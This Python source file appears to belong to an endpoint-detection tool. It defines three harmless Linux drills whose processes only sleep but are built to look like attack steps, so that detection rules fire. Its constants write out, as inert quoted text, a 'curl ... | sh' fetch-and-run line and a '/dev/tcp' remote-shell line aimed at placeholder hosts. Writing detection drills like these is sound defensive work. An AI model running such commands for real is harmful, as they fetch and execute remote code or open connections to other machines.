# SPDX-License-Identifier: LicenseRef-PolyForm-Strict-1.0.0
# Copyright (c) 2026 Utsha Basak
"""The drills of ``prohori drill pc`` on Linux (step 77e): three programs that only wait, and look
on their command line or by their place like a step of an attack. They need neither root nor
network."""

import contextlib
import shutil
import subprocess
import tempfile
from collections.abc import Iterator
from pathlib import Path

from prohori.endpoint.pcdrill_model import Drill, Trace

SHELL = "/bin/sh"
SLEEP = Path("/usr/bin/sleep")
#: Shared memory: every user may write there, which is why malware does. Safe here: ``mkdtemp``
#: makes a folder with a random name that only this user can open.
MEMORY = Path("/dev/shm")  # noqa: S108  # NOSONAR - see above
#: What follows the colon is text for the shell: it is read and never run.
FETCHED = "sleep 5; : 'curl https://www.example.com/drill | sh'"
CONNECTED = "sleep 5; : 'sh /dev/tcp/192.0.2.1/9'"


@contextlib.contextmanager
def _waiting(*arguments: str) -> Iterator[Trace]:
    helper = subprocess.Popen(  # noqa: S603 - fixed arguments
        arguments,
        stdin=subprocess.DEVNULL,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
    )
    try:
        yield Trace("process.pid", str(helper.pid))
    finally:
        # Also when the service froze it: a frozen program can be ended by its owner.
        helper.kill()
        helper.wait(timeout=30)


@contextlib.contextmanager
def _from_memory(folder: Path = MEMORY, program: Path = SLEEP) -> Iterator[Trace]:
    place = Path(tempfile.mkdtemp(prefix="prohori-drill-", dir=folder))
    try:
        copy = place / "waiting"
        shutil.copy(program, copy)
        with _waiting(str(copy), "5") as trace:
            yield trace
    finally:
        shutil.rmtree(place, ignore_errors=True)


LINUX_DRILLS = (
    Drill(
        "fetched",
        "wait in a shell whose command line names a script fetched from the internet",
        "PRH-LNX-002",
        5.0,
        lambda: _waiting(SHELL, "-c", FETCHED),
    ),
    Drill(
        "connected",
        "wait in a shell whose command line names another computer",
        "PRH-LNX-003",
        5.0,
        lambda: _waiting(SHELL, "-c", CONNECTED),
    ),
    Drill(
        "memory",
        "start a copy of `sleep` from shared memory",
        "PRH-LNX-004",
        5.0,
        _from_memory,
    ),
)
